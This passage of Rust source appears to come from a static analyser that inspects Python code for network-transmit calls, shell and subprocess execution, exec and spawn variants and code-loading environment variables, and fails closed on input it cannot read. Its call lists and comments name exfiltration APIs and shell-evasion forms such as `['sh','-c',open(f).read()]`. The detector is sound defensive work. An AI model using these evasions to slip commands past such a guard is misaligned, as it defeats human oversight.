        }
        return false;
    }
    if tokens[range.start].kind == TokenKind::String && range.end == range.start + 1 {
        return true;
    }
    let opener = tokens[range.start].text.as_str();
    matches!(opener, "[" | "{")
        && pairs.get(range.start).copied().flatten() == Some(range.end - 1)
        && is_literal_expression_start(tokens, range.start)
}

fn is_literal_expression_start(tokens: &[Token], open: usize) -> bool {
    let Some(previous) = previous_significant(tokens, open) else {
        return true;
    };
    matches!(
        tokens[previous].text.as_str(),
        "=" | "(" | "[" | "{" | "," | ":" | ";" | "return" | "yield" | "in"
    )
}

fn has_top_level_comma(tokens: &[Token], pairs: &[Option<usize>], range: Range<usize>) -> bool {
    let mut cursor = range.start;
    while cursor < range.end {
        if let Some(close) = pairs.get(cursor).copied().flatten()
            && close > cursor
        {
            cursor = close + 1;
            continue;
        }
        if token_is(tokens, cursor, ",") {
            return true;
        }
        cursor += 1;
    }
    false
}

fn next_non_newline(tokens: &[Token], mut index: usize) -> Option<usize> {
    while index < tokens.len() && tokens[index].kind == TokenKind::Newline {
        index += 1;
    }
    (index < tokens.len()).then_some(index)
}

fn contains_arithmetic_operator(tokens: &[Token]) -> bool {
    tokens.iter().any(|token| {
        matches!(
            token.text.as_str(),
            "+" | "-" | "*" | "**" | "/" | "//" | "%"
        )
    })
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum IntegerValue {
    Finite(i128),
    Large,
}

struct IntegerExpressionParser<'a> {
    tokens: &'a [Token],
    index: usize,
    operations: usize,
}

fn evaluate_integer_expression(tokens: &[Token]) -> Option<IntegerValue> {
    let mut parser = IntegerExpressionParser {
        tokens,
        index: 0,
        operations: 0,
    };
    let value = parser.parse_expression(0, 0)?;
    parser.skip_newlines();
    (parser.index == tokens.len() && parser.operations <= 64).then_some(value)
}

impl IntegerExpressionParser<'_> {
    fn skip_newlines(&mut self) {
        while self
            .tokens
            .get(self.index)
            .is_some_and(|token| token.kind == TokenKind::Newline)
        {
            self.index += 1;
        }
    }

    fn parse_expression(&mut self, minimum_precedence: u8, depth: usize) -> Option<IntegerValue> {
        if depth > MAX_NESTING_DEPTH || self.operations > 64 {
            return None;
        }
        self.skip_newlines();
        let mut left = self.parse_atom(depth + 1)?;
        loop {
            self.skip_newlines();
            let Some(token) = self.tokens.get(self.index) else {
                break;
            };
            let Some((precedence, right_associative)) = integer_operator(&token.text) else {
                break;
            };
            if precedence < minimum_precedence {
                break;
            }
            let operator = token.text.clone();
            self.index += 1;
            self.operations += 1;
            let next_minimum = if right_associative {
                precedence
            } else {
                precedence + 1
            };
            let right = self.parse_expression(next_minimum, depth + 1)?;
            left = apply_integer_operator(&operator, left, right)?;
        }
        Some(left)
    }

    fn parse_atom(&mut self, depth: usize) -> Option<IntegerValue> {
        if depth > MAX_NESTING_DEPTH {
            return None;
        }
        self.skip_newlines();
        let token = self.tokens.get(self.index)?;
        if token_is(self.tokens, self.index, "+") {
            self.index += 1;
            return self.parse_atom(depth + 1);
        }
        if token_is(self.tokens, self.index, "-") {
            self.index += 1;
            return match self.parse_atom(depth + 1)? {
                IntegerValue::Finite(value) => value
                    .checked_neg()
                    .map(IntegerValue::Finite)
                    .or(Some(IntegerValue::Large)),
                IntegerValue::Large => Some(IntegerValue::Large),
            };
        }
        if token_is(self.tokens, self.index, "(") {
            self.index += 1;
            let value = self.parse_expression(0, depth + 1)?;
            self.skip_newlines();
            if !token_is(self.tokens, self.index, ")") {
                return None;
            }
            self.index += 1;
            return Some(value);
        }
        if token.kind != TokenKind::Number {
            return None;
        }
        let value = parse_integer_literal(&token.text)?;
        self.index += 1;
        Some(value)
    }
}

fn integer_operator(value: &str) -> Option<(u8, bool)> {
    match value {
        "+" | "-" => Some((1, false)),
        "*" | "//" | "%" => Some((2, false)),
        "**" => Some((3, true)),
        _ => None,
    }
}

fn parse_integer_literal(value: &str) -> Option<IntegerValue> {
    let compact = value.replace('_', "");
    let lower = compact.to_ascii_lowercase();
    let parsed = if let Some(hex) = lower.strip_prefix("0x") {
        u128::from_str_radix(hex, 16).ok()?
    } else if let Some(oct) = lower.strip_prefix("0o") {
        u128::from_str_radix(oct, 8).ok()?
    } else if let Some(bin) = lower.strip_prefix("0b") {
        u128::from_str_radix(bin, 2).ok()?
    } else if lower.contains('e') {
        // R22-Y-08: Support scientific notation literals such as `1e9`, `1.5e9`.
        let val = lower.parse::<f64>().ok()?;
        if !val.is_finite() || val < 0.0 {
            return Some(IntegerValue::Large);
        }
        if val >= i128::MAX as f64 {
            return Some(IntegerValue::Large);
        }
        return Some(IntegerValue::Finite(val as i128));
    } else {
        lower.parse::<u128>().ok()?
    };
    Some(i128::try_from(parsed).map_or(IntegerValue::Large, IntegerValue::Finite))
}

fn apply_integer_operator(
    operator: &str,
    left: IntegerValue,
    right: IntegerValue,
) -> Option<IntegerValue> {
    let (IntegerValue::Finite(left), IntegerValue::Finite(right)) = (left, right) else {
        return Some(IntegerValue::Large);
    };
    let result = match operator {
        "+" => left.checked_add(right),
        "-" => left.checked_sub(right),
        "*" => left.checked_mul(right),
        "//" => left.checked_div(right),
        "%" => left.checked_rem(right),
        "**" if right >= 0 => {
            if right > u32::MAX as i128 {
                if left == 0 {
                    return Some(IntegerValue::Finite(0));
                }
                if left == 1 {
                    return Some(IntegerValue::Finite(1));
                }
                if left == -1 {
                    return Some(if right % 2 == 0 {
                        IntegerValue::Finite(1)
                    } else {
                        IntegerValue::Finite(-1)
                    });
                }
                return Some(IntegerValue::Large);
            }
            left.checked_pow(right as u32)
        }
        "**" => return None,
        _ => return None,
    };
    Some(result.map_or(IntegerValue::Large, IntegerValue::Finite))
}

fn numeric_value(value: &str) -> u128 {
    let compact = value.replace('_', "");
    let lower = compact.to_ascii_lowercase();
    if let Some(hex) = lower.strip_prefix("0x") {
        u128::from_str_radix(hex, 16).unwrap_or(0)
    } else if let Some(oct) = lower.strip_prefix("0o") {
        u128::from_str_radix(oct, 8).unwrap_or(0)
    } else if let Some(bin) = lower.strip_prefix("0b") {
        u128::from_str_radix(bin, 2).unwrap_or(0)
    } else {
        lower.parse().unwrap_or(0)
    }
}

fn is_network_transmit_call(name: &str, tokens: &[Token], args: &[Range<usize>]) -> bool {
    if name.ends_with(".post")
        || name.ends_with(".put")
        || name.ends_with(".patch")
        || name.ends_with(".send")
        || name.ends_with(".sendall")
    {
        return true;
    }
    if matches!(
        name,
        "requests.post"
            | "requests.put"
            | "requests.patch"
            | "httpx.post"
            | "httpx.put"
            | "httpx.patch"
            | "aiohttp.ClientSession.post"
            | "aiohttp.ClientSession.put"
            | "aiohttp.ClientSession.patch"
            | "smtplib.SMTP.sendmail"
            | "smtplib.SMTP_SSL.sendmail"
            | "ftplib.FTP.storbinary"
            | "ftplib.FTP.storlines"
            | "websocket.send"
            | "websockets.send"
            | "socket.send"
            | "socket.sendall"
    ) {
        return true;
    }
    if matches!(name, "urllib.request.Request" | "urllib.request.urlopen") {
        return urllib_body_argument_present(tokens, args);
    }
    if matches!(
        name,
        "requests.request" | "httpx.request" | "aiohttp.ClientSession.request"
    ) {
        // R22-Y-07: Detect `requests.request` / `httpx.request` transmit calls.
        let has_body_kw = args.iter().any(|arg| {
            ["data", "json", "files", "content"].iter().any(|kw| {
                keyword_argument_value(tokens, arg.clone(), kw)
                    .is_some_and(|val| !is_none_literal(tokens, val))
            })
        });
        if has_body_kw {
            return true;
        }
        let method_arg = args
            .iter()
            .find_map(|arg| keyword_argument_value(tokens, arg.clone(), "method"))
            .or_else(|| {
                args.first()
                    .filter(|arg| !is_keyword_argument((*arg).clone(), tokens))
                    .cloned()
            });
        return match method_arg
            .and_then(|arg| constant_string(tokens, arg, &HashMap::new()))
            .map(|m| m.to_ascii_uppercase())
        {
            Some(method) => !matches!(method.as_str(), "GET" | "HEAD" | "OPTIONS"),
            None => true,
        };
    }
    matches!(
        name,
        "http.client.HTTPConnection.request" | "http.client.HTTPSConnection.request"
    ) && args.first().is_some_and(|arg| {
        constant_string(tokens, arg.clone(), &HashMap::new()).is_some_and(|method| {
            matches!(
                method.to_ascii_uppercase().as_str(),
                "POST" | "PUT" | "PATCH"
            )
        })
    })
}

fn urllib_body_argument_present(tokens: &[Token], args: &[Range<usize>]) -> bool {
    for arg in args {
        if let Some(value) = keyword_argument_value(tokens, arg.clone(), "data")
            && !is_none_literal(tokens, value)
        {
            return true;
        }
    }
    args.get(1).is_some_and(|arg| {
        !is_keyword_argument(arg.clone(), tokens)
            && !is_none_literal(tokens, trim_newlines(tokens, arg.clone()))
    })
}

fn keyword_argument_value(
    tokens: &[Token],
    range: Range<usize>,
    name: &str,
) -> Option<Range<usize>> {
    let range = trim_newlines(tokens, range);
    (range.start + 1 < range.end
        && tokens[range.start].kind == TokenKind::Identifier
        && tokens[range.start].text == name
        && token_is(tokens, range.start + 1, "="))
    .then_some(range.start + 2..range.end)
}

fn is_keyword_argument(range: Range<usize>, tokens: &[Token]) -> bool {
    let range = trim_newlines(tokens, range);
    range.start + 1 < range.end
        && tokens[range.start].kind == TokenKind::Identifier
        && token_is(tokens, range.start + 1, "=")
}

fn is_none_literal(tokens: &[Token], range: Range<usize>) -> bool {
    let range = trim_newlines(tokens, range);
    range.end == range.start + 1 && token_is(tokens, range.start, "None")
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum SubprocessAssessment {
    Clear,
    Hazard,
    Incomplete,
}

fn assess_protected_subprocess_delete(
    call: &CallSite,
    tokens: &[Token],
    constants: &ConstantMap,
) -> SubprocessAssessment {
    // U25-R5b (Reviewer F1, Reviewer H1): every process API the analysis can name
    // is read, not only `subprocess.*` and `os.system`. Before, a heredoc
    // `os.popen(x)`, `os.execv('/bin/sh', ['sh', '-c', x])` or
    // `asyncio.create_subprocess_shell(x)` was analysis Safe and an Allow.
    if let Some((words, unread, hazardous_env)) = exec_family_words(call, tokens, constants) {
        let assessment = assess_command_words(&words, false, unread, 0);
        return if hazardous_env {
            combine_subprocess_assessments(SubprocessAssessment::Incomplete, assessment)
        } else {
            assessment
        };
    }
    // Code run by file or module name (review #13605 S2, H28-02): `runpy` runs
    // code the analysis does not see; `importlib.import_module` and
    // `__import__` with a name it cannot read may import anything.
    match call.name.as_str() {
        "runpy.run_path" | "runpy.run_module" => return SubprocessAssessment::Incomplete,
        "importlib.import_module" | "__import__" | "builtins.__import__" => {
            let named = call
                .args
                .first()
                .and_then(|first| argument_word(tokens, first.clone(), constants));
            return if named.is_some() {
                SubprocessAssessment::Clear
            } else {
                SubprocessAssessment::Incomplete
            };
        }
        _ => {}
    }
    if !is_shell_string_api(&call.name)
        && !matches!(
            call.name.as_str(),
            "subprocess.run"
                | "subprocess.Popen"
                | "subprocess.call"
                | "subprocess.check_call"
                | "subprocess.check_output"
                | "asyncio.create_subprocess_shell"
                | "pty.spawn"
        )
    {
        return SubprocessAssessment::Clear;
    }
    let Some(first) = call.args.first() else {
        return SubprocessAssessment::Clear;
    };
    let first = strip_args_keyword(tokens, first.clone());
    if is_shell_string_api(&call.name) {
        return assess_subprocess_command(call, tokens, constants, first, true, None);
    }
    if call.name == "pty.spawn" {
        // A string or a vector, run without a shell.
        return assess_subprocess_command(call, tokens, constants, first, false, None);
    }
    // U25-R5 (Reviewer F2, Reviewer G2): `executable=` replaces the program (with
    // the shell on, the shell). A `shell=` or `executable=` value, a further
    // positional argument (Popen's third is `executable`) or a `*`/`**`
    // argument the analysis cannot read leaves what runs unknown.
    let executable = executable_keyword(call, tokens);
    let program = match &executable {
        ExecutableKeyword::Literal(program) => Some(program.as_str()),
        _ => None,
    };
    let shell = if call.name == "asyncio.create_subprocess_shell" {
        ShellMode::On
    } else {
        shell_mode(call, tokens)
    };
    let assessment = match shell {
        ShellMode::On => assess_subprocess_command(call, tokens, constants, first, true, program),
        ShellMode::Off => assess_subprocess_command(call, tokens, constants, first, false, program),
        ShellMode::Unknown => combine_subprocess_assessments(
            assess_subprocess_command(call, tokens, constants, first.clone(), true, program),
            assess_subprocess_command(call, tokens, constants, first, false, program),
        ),
    };
    if shell == ShellMode::Unknown
        || matches!(executable, ExecutableKeyword::Unread)
        || call_has_unread_options(call, tokens)
    {
        return combine_subprocess_assessments(SubprocessAssessment::Incomplete, assessment);
    }
    assessment
}

/// One process call's command, read with the shell on or off and with the
/// program `executable=` names, if any.
fn worst_subprocess(a: SubprocessAssessment, b: SubprocessAssessment) -> SubprocessAssessment {
    match (a, b) {
        (SubprocessAssessment::Hazard, _) | (_, SubprocessAssessment::Hazard) => {
            SubprocessAssessment::Hazard
        }
        (SubprocessAssessment::Incomplete, _) | (_, SubprocessAssessment::Incomplete) => {
            SubprocessAssessment::Incomplete
        }
        (SubprocessAssessment::Clear, SubprocessAssessment::Clear) => SubprocessAssessment::Clear,
    }
}

fn assess_subprocess_command(
    call: &CallSite,
    tokens: &[Token],
    constants: &ConstantMap,
    first: Range<usize>,
    shell_on: bool,
    program: Option<&str>,
) -> SubprocessAssessment {
    // U25-R5 (review #13527/#13551, review #13535/#13548, Coordinator #13532):
    // a subprocess command written as a list or tuple is read element by
    // element. Collecting every string token of the argument let an unread
    // element vanish, so `['sh', '-c', open(f).read()]` read as a bare
    // `sh -c` and was Clear. An unread element now stands as
    // [`UNKNOWN_WORD`]: it decides when it is the program, or an operand of a
    // shell, an interpreter, a wrapper or a delete; an operand of an
    // ordinary tool stays Clear (option injection there is residual R6).
    if !is_shell_string_api(&call.name)
        && let CommandVector::Words(words, unread) = command_vector(tokens, first.clone())
    {
        return assess_vector(&words, unread, shell_on, program);
    }
    let first_tokens = &tokens[first.clone()];
    let literal_strings = first_tokens
        .iter()
        .filter(|token| token.kind == TokenKind::String)
        .map(|token| decode_simple_escapes(&token.text))
        .collect::<Vec<_>>();
    let resolved_constants = if literal_strings.is_empty() {
        constant_strings(tokens, first.clone(), constants)
    } else {
        Vec::new()
    };
    let resolved_constant = !resolved_constants.is_empty();
    let candidate_sets: Vec<Vec<String>> = if !literal_strings.is_empty() {
        vec![literal_strings]
    } else if resolved_constant {
        resolved_constants.into_iter().map(|s| vec![s]).collect()
    } else {
        // U25-R5: the whole command unread (`subprocess.run(command)`): its
        // program is unknown, whether or not a shell runs it.
        return SubprocessAssessment::Incomplete;
    };
    let unresolved_python_argument = !resolved_constant
        && first_tokens
            .iter()
            .any(|token| token.kind == TokenKind::Identifier && !is_string_prefix(&token.text));
    let mut worst = SubprocessAssessment::Clear;
    for mut strings in candidate_sets {
        let vector_form = !is_shell_string_api(&call.name)
            && !shell_on
            && !strings[0]
                .chars()
                .any(|character| character.is_whitespace() || matches!(character, ';' | '|' | '&'));
        if let Some(program) = program {
            // U25-R5: `executable=` runs this program, with the string as its
            // name (no shell) or as the text of the shell it names.
            if vector_form {
                strings[0] = program.to_owned();
            } else if !(shell_on && is_shell_name(&normalized_command_word(program))) {
                worst = worst_subprocess(worst, SubprocessAssessment::Incomplete);
                continue;
            }
        }
        let structured = !vector_form
            && strings.iter().any(|value| {
                let (commands, heredoc) = shell_text_before_heredoc_body(value);
                heredoc || shell_text_has_unread_structure(commands)
            });
        let words = if vector_form {
            strings
        } else {
            strings
                .iter()
                .flat_map(|value| split_shell_words(shell_text_before_heredoc_body(value).0))
                .collect()
        };
        let mut assessment =
            assess_command_words(&words, !vector_form, unresolved_python_argument, 0);
        // U25-R5 (Reviewer F3): shell text with a subshell, a group or a process
        // substitution is not read.
        if structured && assessment == SubprocessAssessment::Clear {
            assessment = SubprocessAssessment::Incomplete;
        }
        // U25-R5: part of the text is unread. Through a shell that part is
        // command text and may hold any command (`'ls ' + d` with `d = '; …'`);
        // without one, a string command is a single program path, so the unread
        // part is part of the program (`'python' + v`).
        if unresolved_python_argument && assessment == SubprocessAssessment::Clear {
            assessment = SubprocessAssessment::Incomplete;
        }
        worst = worst_subprocess(worst, assessment);
    }
    worst
}

/// A process API that runs its string through the shell, like `os.system`
/// (U25-R5b); `posix` and `nt` are the modules `os` re-exports.
fn is_shell_string_api(name: &str) -> bool {
    match os_function(name) {
        Some(function) => matches!(function, "system" | "popen"),
        None => matches!(name, "subprocess.getoutput" | "subprocess.getstatusoutput"),
    }
}

/// The function name of an `os`, `posix` or `nt` call (`posix.system` →
/// `system`).
fn os_function(name: &str) -> Option<&str> {
    ["os.", "posix.", "nt."]
        .iter()
        .find_map(|module| name.strip_prefix(module))
}

/// How a process API that takes the program apart from its arguments lays
/// them out (U25-R5b).
enum ExecShape {
    /// `os.exec*v*`, `os.spawn*v*`, `os.posix_spawn*`: a vector whose first
    /// element is the display name (and applet name for multicall binaries
    /// like `busybox`/`toybox`); `has_env` marks `ve`/`vpe`/`posix_spawn*`.
    Vector { has_env: bool },
    /// `os.exec*l*`, `os.spawn*l*`: one argument each, the first the display
    /// name (or multicall applet); the `e` variants end with the environment.
    List { environment_last: bool },
    /// `asyncio.create_subprocess_exec(program, *args, env=...)`.
    Arguments,
}

/// The words an `os.exec*`, `os.spawn*`, `os.posix_spawn*` or
/// `asyncio.create_subprocess_exec` call runs: the program it is given
/// (preserving `argv[0]` as the applet name when executing a multicall binary
/// such as `busybox` or `toybox`; `H699-04`/`C699-02`), then its arguments;
/// `unread` says whether any word could not be read; `hazardous_env` says
/// whether an explicit `env` mapping sets a code-loading or self-protection
/// variable or cannot be statically verified.
fn exec_family_words(
    call: &CallSite,
    tokens: &[Token],
    constants: &ConstantMap,
) -> Option<(Vec<String>, bool, bool)> {
    let name = call.name.as_str();
    let function = os_function(name).unwrap_or_default();
    let (program_at, shape) = if let Some(variant) = function.strip_prefix("exec") {
        (0, exec_variant_shape(variant)?)
    } else if matches!(function, "posix_spawn" | "posix_spawnp") {
        (0, ExecShape::Vector { has_env: true })
    } else if let Some(variant) = function.strip_prefix("spawn") {
        // The first argument is the mode (`os.P_WAIT`).
        (1, exec_variant_shape(variant)?)
    } else if name == "asyncio.create_subprocess_exec" {
        (0, ExecShape::Arguments)
    } else {
        return None;
    };
    let positional: Vec<Range<usize>> = call
        .args
        .iter()
        .filter(|arg| !is_keyword_argument((*arg).clone(), tokens))
        .cloned()
        .collect();
    let mut unread = false;
    let mut word = |range: Option<&Range<usize>>| {
        range
            .and_then(|range| argument_word(tokens, range.clone(), constants))
            .unwrap_or_else(|| {
                unread = true;
                UNKNOWN_WORD.to_owned()
            })
    };
    let program = word(positional.get(program_at));
    let program_canon = crate::command_facts::wrappers::canonical_program_name(&program);
    let is_multicall = matches!(program_canon.as_str(), "busybox" | "toybox");
    let mut words = vec![program];
    let rest = positional.get(program_at + 1..).unwrap_or_default();
    let mut env_range: Option<Range<usize>> = call
        .args
        .iter()
        .find_map(|arg| keyword_argument_value(tokens, arg.clone(), "env"));
    match shape {
        ExecShape::Vector { has_env } => {
            let arguments = match rest.first() {
                Some(range) => match command_vector(tokens, range.clone()) {
                    CommandVector::Words(arguments, arguments_unread) => {
                        unread |= arguments_unread;
                        arguments
                    }
                    CommandVector::NotAVector => {
                        unread = true;
                        vec![UNKNOWN_WORD.to_owned(), UNKNOWN_WORD.to_owned()]
                    }
                },
                None => Vec::new(),
            };
            if is_multicall
                && let Some(argv0) = arguments.first()
                && !matches!(
                    crate::command_facts::wrappers::canonical_program_name(argv0).as_str(),
                    "busybox" | "toybox"
                )
            {
                words.extend(arguments);
            } else {
                words.extend(arguments.into_iter().skip(1));
            }
            if has_env && env_range.is_none() {
                env_range = rest.get(1).cloned();
            }
        }
        ExecShape::List { environment_last } => {
            let end = rest.len().saturating_sub(usize::from(environment_last));
            if environment_last && env_range.is_none() {
                env_range = rest.last().cloned();
            }
            let keep_argv0 = is_multicall
                && rest.first().is_some_and(|range| {
                    let argv0 = argument_word(tokens, range.clone(), constants)
                        .unwrap_or_else(|| UNKNOWN_WORD.to_owned());
                    !matches!(
                        crate::command_facts::wrappers::canonical_program_name(&argv0).as_str(),
                        "busybox" | "toybox"
                    )
                });
            let skip_count = usize::from(!keep_argv0);
            for range in rest.iter().take(end).skip(skip_count) {
                words.push(word(Some(range)));
            }
        }
        ExecShape::Arguments => {
            for range in rest {
                words.push(word(Some(range)));
            }
        }
    }
    let hazardous_env =
        env_range.is_some_and(|range| env_mapping_is_hazardous_or_unread(tokens, range, constants));
    Some((words, unread, hazardous_env))
}

/// `v`, `ve`, `vp`, `vpe`, `l`, `le`, `lp`, `lpe` after `os.exec`/`os.spawn`.
fn exec_variant_shape(variant: &str) -> Option<ExecShape> {
    match variant {
        "v" | "ve" | "vp" | "vpe" => Some(ExecShape::Vector {
            has_env: variant.ends_with('e'),
        }),
        "l" | "le" | "lp" | "lpe" => Some(ExecShape::List {
            environment_last: variant.ends_with('e'),
        }),
        _ => None,
    }
}

/// Inspect an explicit `env` mapping passed to `os.exec*e`, `os.spawn*e`,
/// `os.posix_spawn*`, or `asyncio.create_subprocess_exec` (`H699-04`/`C699-02`).
/// Returns `true` if any key is a code-loading / self-protection env var or if
/// the mapping cannot be statically verified as benign.
fn env_mapping_is_hazardous_or_unread(
    tokens: &[Token],
    range: Range<usize>,
    constants: &ConstantMap,
) -> bool {
    let range = trim_newlines(tokens, range);
    if range.is_empty() || is_none_literal(tokens, range.clone()) {
        return false;
    }
    // Plain `os.environ` / `os.environ.copy()` inherits unchanged.
    let non_nl: Vec<&Token> = range
        .clone()
        .map(|i| &tokens[i])
        .filter(|t| t.kind != TokenKind::Newline)
        .collect();
    let texts: Vec<&str> = non_nl.iter().map(|t| t.text.as_str()).collect();
    if matches!(
        texts.as_slice(),
        ["os" | "posix" | "nt", ".", "environ"]
            | ["os" | "posix" | "nt", ".", "environ", ".", "copy", "(", ")"]
    ) {
        return false;
    }
    // Dict literal `{ k: v, ... }`.
    if non_nl.len() >= 2
        && non_nl.first().is_some_and(|t| t.text == "{")
        && non_nl.last().is_some_and(|t| t.text == "}")
    {
        let mut cursor = range.start + 1;
        let close = range.end - 1;
        let mut entry_start = cursor;
        let mut depth = 0usize;
        let mut entries: Vec<Range<usize>> = Vec::new();
        while cursor < close {
            match tokens[cursor].text.as_str() {
                "(" | "[" | "{" if tokens[cursor].kind == TokenKind::Symbol => depth += 1,
                ")" | "]" | "}" if tokens[cursor].kind == TokenKind::Symbol => {
                    depth = depth.saturating_sub(1);
                }
                "," if depth == 0 && tokens[cursor].kind == TokenKind::Symbol => {
                    entries.push(entry_start..cursor);
                    entry_start = cursor + 1;
                }
                _ => {}
            }
            cursor += 1;
        }
        if entry_start < close {
            entries.push(entry_start..close);
        }
        for entry in entries {
            let entry = trim_newlines(tokens, entry);
            if entry.is_empty() {
                continue;
            }
            // Dict unpacking (`**other`) is unread -> fail closed.
            if token_is(tokens, entry.start, "**") {
                return true;
            }
            let mut colon = None;
            let mut d = 0usize;
            for idx in entry.clone() {
                match tokens[idx].text.as_str() {
                    "(" | "[" | "{" if tokens[idx].kind == TokenKind::Symbol => d += 1,
                    ")" | "]" | "}" if tokens[idx].kind == TokenKind::Symbol => {
                        d = d.saturating_sub(1);
                    }
                    ":" if d == 0 && tokens[idx].kind == TokenKind::Symbol => {
                        colon = Some(idx);
                        break;
                    }
                    _ => {}
                }
            }
            let Some(colon_idx) = colon else {
                return true;
            };
            let Some(key) = argument_word(tokens, entry.start..colon_idx, constants) else {
                return true;
            };
            if is_code_loading_env_name(&key) {
                return true;
            }
        }
        return false;
    }
    // `dict(KEY=val, ...)` call.
    if non_nl.len() >= 3
        && non_nl[0].kind == TokenKind::Identifier
        && non_nl[0].text == "dict"
        && non_nl[1].text == "("
        && non_nl.last().is_some_and(|t| t.text == ")")
    {
        let open_idx = range.start + 1;
        let close_idx = range.end - 1;
        let mut cursor = open_idx + 1;
        let mut arg_start = cursor;
        let mut depth = 0usize;
        let mut args = Vec::new();
        while cursor < close_idx {
            match tokens[cursor].text.as_str() {
                "(" | "[" | "{" if tokens[cursor].kind == TokenKind::Symbol => depth += 1,
                ")" | "]" | "}" if tokens[cursor].kind == TokenKind::Symbol => {
                    depth = depth.saturating_sub(1);
                }
                "," if depth == 0 && tokens[cursor].kind == TokenKind::Symbol => {
                    args.push(arg_start..cursor);
                    arg_start = cursor + 1;
                }
                _ => {}
            }
            cursor += 1;
        }
        if arg_start < close_idx {
            args.push(arg_start..close_idx);
        }
        for arg in args {
            let arg = trim_newlines(tokens, arg);
            if arg.is_empty() {
                continue;
            }
            if is_keyword_argument(arg.clone(), tokens) {
                if is_code_loading_env_name(&tokens[arg.start].text) {
                    return true;
                }
            } else {
                return true;
            }
        }
        return false;
    }
    // Unread dynamic env mapping -> fail closed.
    true
}

/// One literal or constant string argument; a name, a call, a starred
/// argument or anything else is unread.
fn argument_word(tokens: &[Token], range: Range<usize>, constants: &ConstantMap) -> Option<String> {
    let range = trim_newlines(tokens, range);
    let indices: Vec<usize> = range
        .clone()
        .filter(|&index| tokens[index].kind != TokenKind::Newline)
        .collect();
    literal_string_element(tokens, &indices).or_else(|| constant_string(tokens, range, constants))
}

/// Stands for an element or text part the analysis did not read (U25-R5).
/// It reads as a command substitution, so as a program, as shell text or as
/// a wrapper's command it is unanalysed.
const UNKNOWN_WORD: &str = "$(mw-unread)";

/// `subprocess.run(args=[…])` names the command by keyword.
fn strip_args_keyword(tokens: &[Token], range: Range<usize>) -> Range<usize> {
    let range = trim_newlines(tokens, range);
    if range.end >= range.start + 3
        && token_is(tokens, range.start, "args")
        && token_is(tokens, range.start + 1, "=")
    {
        range.start + 2..range.end
    } else {
        range
    }
}

/// The first argument of a `subprocess` call, read as an argument vector
/// (U25-R5).
enum CommandVector {
    /// Not a list or tuple display, nor a literal split: the string path.
    NotAVector,
    /// The words of a display, or of a literal string split into words, with
    /// each unread element as [`UNKNOWN_WORD`]; `true` when any was unread.
    Words(Vec<String>, bool),
}

fn command_vector(tokens: &[Token], range: Range<usize>) -> CommandVector {
    let range = trim_newlines(tokens, range);
    if let Some(words) = literal_split(tokens, range.clone()) {
        return CommandVector::Words(words, false);
    }
    if range.end < range.start + 2 {
        return CommandVector::NotAVector;
    }
    let open = &tokens[range.start];
    let close = &tokens[range.end - 1];
    let bracketed = open.kind == TokenKind::Symbol
        && close.kind == TokenKind::Symbol
        && matches!(
            (open.text.as_str(), close.text.as_str()),
            ("[", "]") | ("(", ")")
        );
    if !bracketed {
        return CommandVector::NotAVector;
    }
    let mut elements: Vec<Vec<usize>> = Vec::new();
    let mut current = Vec::new();
    let mut depth = 0usize;
    let mut comma = false;
    for (index, token) in tokens
        .iter()
        .enumerate()
        .take(range.end - 1)
        .skip(range.start + 1)
    {
        match token.kind {
            TokenKind::Newline => continue,
            TokenKind::Symbol if matches!(token.text.as_str(), "(" | "[" | "{") => depth += 1,
            TokenKind::Symbol if matches!(token.text.as_str(), ")" | "]" | "}") => {
                // The opening bracket closed before the end (`(a)(b)`): not
                // one display.
                let Some(next) = depth.checked_sub(1) else {
                    return CommandVector::NotAVector;
                };
                depth = next;
            }
            TokenKind::Symbol if token.text == "," && depth == 0 => {
                comma = true;
                elements.push(std::mem::take(&mut current));
                continue;
            }
            _ => {}
        }
        current.push(index);
    }
    if depth != 0 {
        return CommandVector::NotAVector;
    }
    if !current.is_empty() {
        elements.push(current);
    }
    // `("ls")` is a parenthesised string, not a tuple.
    if open.text == "(" && !comma {
        return CommandVector::NotAVector;
    }
    let mut unread = false;
    let words = elements
        .iter()
        .map(|element| {
            literal_string_element(tokens, element).unwrap_or_else(|| {
                unread = true;
                UNKNOWN_WORD.to_owned()
            })
        })
        .collect();
    CommandVector::Words(words, unread)
}

/// One element made only of adjacent string literals, each with at most a
/// non-formatting prefix. A name, a call, an operator, a starred element or
/// an f-string is not literal.
fn literal_string_element(tokens: &[Token], indices: &[usize]) -> Option<String> {
    let mut value = String::new();
    let mut position = 0;
    while position < indices.len() {
        let token = &tokens[indices[position]];
        match token.kind {
            TokenKind::String => {
                value.push_str(&decode_simple_escapes(&token.text));
                position += 1;
            }
            TokenKind::Identifier => {
                let prefix = token.text.to_ascii_lowercase();
                let next = indices
                    .get(position + 1)
                    .map(|&next| &tokens[next])
                    .filter(|next| next.kind == TokenKind::String)?;
                if !matches!(prefix.as_str(), "r" | "b" | "u" | "br" | "rb") {
                    return None;
                }
                if prefix.contains('r') {
                    value.push_str(&next.text);
                } else {
                    value.push_str(&decode_simple_escapes(&next.text));
                }
                position += 2;
            }
            _ => return None,
        }
    }
    (!indices.is_empty()).then_some(value)
}

/// `'git status'.split()` or `shlex.split('git log -1')`: a literal command
/// split into words, read like a display of those words (U25-R5).
fn literal_split(tokens: &[Token], range: Range<usize>) -> Option<Vec<String>> {
    let significant: Vec<&Token> = tokens[range]
        .iter()
        .filter(|token| token.kind != TokenKind::Newline)
        .collect();
    let texts: Vec<&str> = significant
        .iter()
        .map(|token| token.text.as_str())
        .collect();
    match texts.as_slice() {
        [_, ".", "split", "(", ")"] if significant[0].kind == TokenKind::String => Some(
            decode_simple_escapes(&significant[0].text)
                .split_whitespace()
                .map(str::to_owned)
                .collect(),
        ),
        ["shlex", ".", "split", "(", _, ")"] if significant[4].kind == TokenKind::String => Some(
            split_shell_words(&decode_simple_escapes(&significant[4].text)),
        ),
        _ => None,
    }
}

/// A vector command. With the shell on, its first element is the shell's
/// command text (POSIX), run by the shell `executable=` names, if any;
/// without it, `executable=` replaces the program.
fn assess_vector(
    words: &[String],
    unread: bool,
    shell_on: bool,
    program: Option<&str>,
) -> SubprocessAssessment {
    if shell_on {
        if program.is_some_and(|program| !is_shell_name(&normalized_command_word(program))) {
            return SubprocessAssessment::Incomplete;
        }
        let Some(text) = words.first() else {
            return SubprocessAssessment::Clear;
        };
        return assess_shell_text(text, unread, 0);
    }
    match (program, words.split_first()) {
        (Some(program), Some((_, arguments))) => {
            let mut replaced = vec![program.to_owned()];
            replaced.extend_from_slice(arguments);
            assess_command_words(&replaced, false, unread, 0)
        }
        _ => assess_command_words(words, false, unread, 0),
